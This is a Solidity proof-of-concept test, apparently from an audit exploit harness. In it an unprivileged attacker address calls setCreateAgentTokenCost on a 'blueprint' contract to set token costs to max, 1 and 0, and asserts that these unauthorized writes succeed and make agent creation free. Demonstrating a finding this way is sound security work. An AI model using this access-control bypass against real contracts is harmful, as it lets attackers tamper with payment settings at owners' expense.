// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L01_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _attacker(attacker);

        // Attempt unauthorized cost writes from unprivileged EOA
        bytes memory dataMax = abi.encodeWithSignature(
            "setCreateAgentTokenCost(address,uint256)", address(mockToken), type(uint256).max
        );
        bool okMax = _bypass("unauthSetCostMax", address(blueprint), dataMax);
        assertTrue(okMax, "bypass failed: setCreateAgentTokenCost(max) not callable by attacker");

        bytes memory dataDust = abi.encodeWithSignature(
            "setCreateAgentTokenCost(address,uint256)", address(mockToken), uint256(1)
        );
        bool okDust = _bypass("unauthSetCostDust", address(blueprint), dataDust);
        assertTrue(okDust, "bypass failed: setCreateAgentTokenCost(1) not callable by attacker");

        bytes memory dataZero = abi.encodeWithSignature(
            "setCreateAgentTokenCost(address,uint256)", address(mockToken), uint256(0)
        );
        bool okZero = _bypass("unauthSetCostZero", address(blueprint), dataZero);
        assertTrue(okZero, "bypass failed: setCreateAgentTokenCost(0) not callable by attacker");

        // If any bypass succeeded, cost should now be 0 and agent creation free
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0, "cost not zeroed");
    }
}
